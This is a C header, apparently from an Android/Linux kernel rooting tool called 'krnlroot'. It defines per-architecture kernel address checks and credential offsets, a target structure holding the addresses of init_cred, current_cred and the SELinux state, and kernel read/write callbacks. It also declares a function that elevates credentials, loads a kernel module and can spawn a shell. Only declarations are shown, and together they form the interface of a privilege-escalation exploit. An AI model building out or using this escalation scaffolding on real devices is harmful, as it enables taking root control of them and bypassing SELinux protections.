#ifndef KRNLROOT_H
#define KRNLROOT_H

#include <stdint.h>
#include <stdbool.h>
#include <stddef.h>

#define KRNLROOT_VERSION "0.2.0-guarded"
#define KRNL_PROP_MAX    92
#define GUARD_LOCK_PATH  "/data/local/tmp/.krnlroot_armed"

#if defined(__aarch64__)
#define KRNL_ARCH_LIB        "arm64"
#define IS_VALID_KADDR(addr) ((addr) >= 0xffffff8000000000ULL && ((addr) & 0x3ULL) == 0)
#define DEFAULT_CRED_CAP_OFF 48U
#elif defined(__arm__)
#define KRNL_ARCH_LIB        "arm"
#define IS_VALID_KADDR(addr) ((addr) >= 0x80000000ULL && ((addr) & 0x3ULL) == 0)
#define DEFAULT_CRED_CAP_OFF 40U
#else
#define KRNL_ARCH_LIB        "x86_64"
#define IS_VALID_KADDR(addr) ((addr) >= 0xffff800000000000ULL && ((addr) & 0x3ULL) == 0)
#define DEFAULT_CRED_CAP_OFF 48U
#endif

typedef struct {
    char device_codename[KRNL_PROP_MAX];
    char product_model[KRNL_PROP_MAX];
    char security_patch[KRNL_PROP_MAX];
    char kernel_release[128];
    char kmi_version[32];
    uint32_t cred_cap_offset;
    uint32_t selinux_enforcing_off;
    uint64_t full_cap_mask;
    uint64_t init_cred_addr;
    uint64_t current_cred_addr;
    uint64_t selinux_state_addr;
} krnl_target_t;

typedef struct {
    bool initialized;
    int (*kread)(uint64_t kaddr, void *buf, size_t len);
    int (*kwrite)(uint64_t kaddr, const void *buf, size_t len);
    void (*cleanup)(void);
} krnl_rw_ops_t;

int krnl_detect_target(krnl_target_t *target);
int krnl_guard_preflight(bool force);
void krnl_guard_disarm(void);
int krnl_guard_verify_cred(const krnl_target_t *t, const krnl_rw_ops_t *rw);
int krnl_guard_verify_selinux(const krnl_target_t *t, const krnl_rw_ops_t *rw);
int krnl_elevate_and_handoff(krnl_target_t *target, krnl_rw_ops_t *rw,
                             const char *ko_path, bool spawn_shell);

#endif
